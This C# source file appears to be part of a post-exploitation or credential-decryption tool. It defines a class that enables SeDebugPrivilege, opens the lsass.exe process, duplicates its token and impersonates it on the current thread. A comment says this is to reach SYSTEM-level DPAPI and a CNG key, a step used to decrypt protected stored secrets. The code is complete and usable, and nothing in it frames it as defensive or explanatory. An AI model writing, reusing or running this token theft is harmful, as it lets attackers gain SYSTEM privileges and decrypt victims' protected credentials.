using System;
using System.Runtime.InteropServices;

// Thread impersonation of lsass.exe, for SYSTEM DPAPI and the CNG key.
public static class Sys {
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool OpenProcessToken(IntPtr p, uint access, out IntPtr tok);
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool DuplicateTokenEx(IntPtr tok, uint access, IntPtr sd, int level, int type, out IntPtr dup);
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool SetThreadToken(IntPtr thread, IntPtr tok);
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool RevertToSelf();
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

  [StructLayout(LayoutKind.Sequential)]
  struct Luid { public uint Low; public int High; }
  [StructLayout(LayoutKind.Sequential)]
  struct Priv { public Luid luid; public uint attrs; }
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool LookupPrivilegeValue(string system, string name, out Luid luid);
  [DllImport("advapi32.dll", SetLastError = true)]
  static extern bool AdjustTokenPrivileges(IntPtr tok, bool disable, ref Priv p, uint len, IntPtr prior, IntPtr ret);

  public static bool Active;

  public static string ImpersonateLsass() {
    IntPtr self, tok, dup, proc;
    if (!OpenProcessToken(System.Diagnostics.Process.GetCurrentProcess().Handle, 0x28, out self)) return "self" + Marshal.GetLastWin32Error();
    Luid luid;
    LookupPrivilegeValue(null, "SeDebugPrivilege", out luid);
    var p = new Priv();
    p.luid = luid;
    p.attrs = 2;
    AdjustTokenPrivileges(self, false, ref p, 0, IntPtr.Zero, IntPtr.Zero);

    proc = OpenProcess(0x1000, false, System.Diagnostics.Process.GetProcessesByName("lsass")[0].Id);
    if (proc == IntPtr.Zero) return "open" + Marshal.GetLastWin32Error();
    if (!OpenProcessToken(proc, 0x0002 | 0x0008, out tok)) return "token" + Marshal.GetLastWin32Error();
    if (!DuplicateTokenEx(tok, 0x02000000, IntPtr.Zero, 2, 2, out dup)) return "dup" + Marshal.GetLastWin32Error();
    if (!SetThreadToken(IntPtr.Zero, dup)) return "set" + Marshal.GetLastWin32Error();
    Active = true;
    return "ok";
  }

  public static void Revert() {
    if (Active) { RevertToSelf(); Active = false; }
  }
}
